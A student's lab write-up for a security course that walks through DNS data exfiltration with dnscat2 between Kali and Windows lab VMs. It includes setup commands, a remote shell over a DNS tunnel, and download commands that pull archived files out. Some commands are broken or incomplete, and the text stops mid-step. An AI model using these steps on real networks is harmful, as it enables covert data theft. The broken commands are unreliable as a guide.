## [Task 4](https://github.com/sophialevasseur/SEC-335/wiki/Week-4-%E2%80%90-Staging-and-Exfiltration-(Task-4))

## 🌹DNS🌹
### ⚡How do attackers use DNS data exfiltration?⚡
* DNS data exfiltration is a method used by hackers to extract data by exploiting the Domain Name Service (DNS). They do this by removing confidential data and embedding it inside a DNS packet. DNS packets for the most part don't trigger firewalls so it can easily leave the organizations networks through these DNS packets. 


### ⚡Setting up DNScat2 on Kali and Windows⚡
* **KALI VM**: Download DNScat2 with the following command:
   * `sudo apt install dnscat2`
<img width="515" height="254" alt="image" src="https://github.com/user-attachments/assets/b624c99f-f447-4dc6-85e7-633cb5448621" />

***

* **KALI VM**: Start the DNScat2 Server. Keep a note of the secret key it generates because you will need it for the client server.
   * `sudo dnscat2-server`

***

<img width="894" height="390" alt="image" src="https://github.com/user-attachments/assets/67978f32-141e-4bb2-9441-d5c6594301c2" />

***


* **Windows VM**: Download DNScat2 using PowerShell and the following command: 
   * `Invoke-WebRequest -Uri "https://downloads.skullsecurity.org/dnscat2/dnscat2-v0.07-client-win32.zip" -OutFile "C:\temp\dnscat2.zip"`
<img width="727" height="166" alt="image" src="https://github.com/user-attachments/assets/5f120986-55d8-40d1-ba12-e9f027c62041" />

***


* **Windows VM**: Run dnscat2 on Windows: 
   * `dnscat2.exe --secret=<your_secret_key> 10.0.17.49`
   * My command here did not work.
<img width="636" height="203" alt="image" src="https://github.com/user-attachments/assets/6b4a70aa-d9d9-4723-867d-0a7266fd5e19" />

### Troubleshooting🔨 
* Windows dns2cat was corrupt so we are going to use the docker version:
* KALI VM: 
   * `sudo apt update`
   * `sudo apt install docker.io`
   * `sudo docker run --rm -ti --privileged -p 53:53/udp -e DOMAIN_NAME="your_domain_name" --name dnscat2 arno0x0x/dnscat2`

* Note your secret key and save it to a file on Kali named key.txt
   * `echo <secret key> key.txt`

* Start up your listener on kali 
   * `python3 -m 8000`

* Curl the file to your windows machine: 
   * `curl http://10.0.17.xx:8000/key.txt`

* **KALI VM**: View sessions and interact with session 1:
   * `sessions`
   * `session -i 1`


### ⚡Exfiltrating the File via DNS⚡
* **KALI VM**: Open a DNS tunnel to the windows machine:
   * `shell`

* **KALI VM**: Since they were already archived, all we have to do is exfiltrate them over: 
   * `download C:\temp\archives\enum_out.tar.gz /tmp/` 

* Steps if they weren't archived already: 
* **KALI VM**: Now that we are in our Windows box, exfiltrate one of the archive files:  
   * `Compress-Archive C:\temp\archives\* C:\temp\archives\exfil.zip`

* **KALI VM**: download the 
   * download C:\temp\archives\exfil.zip /tmpvh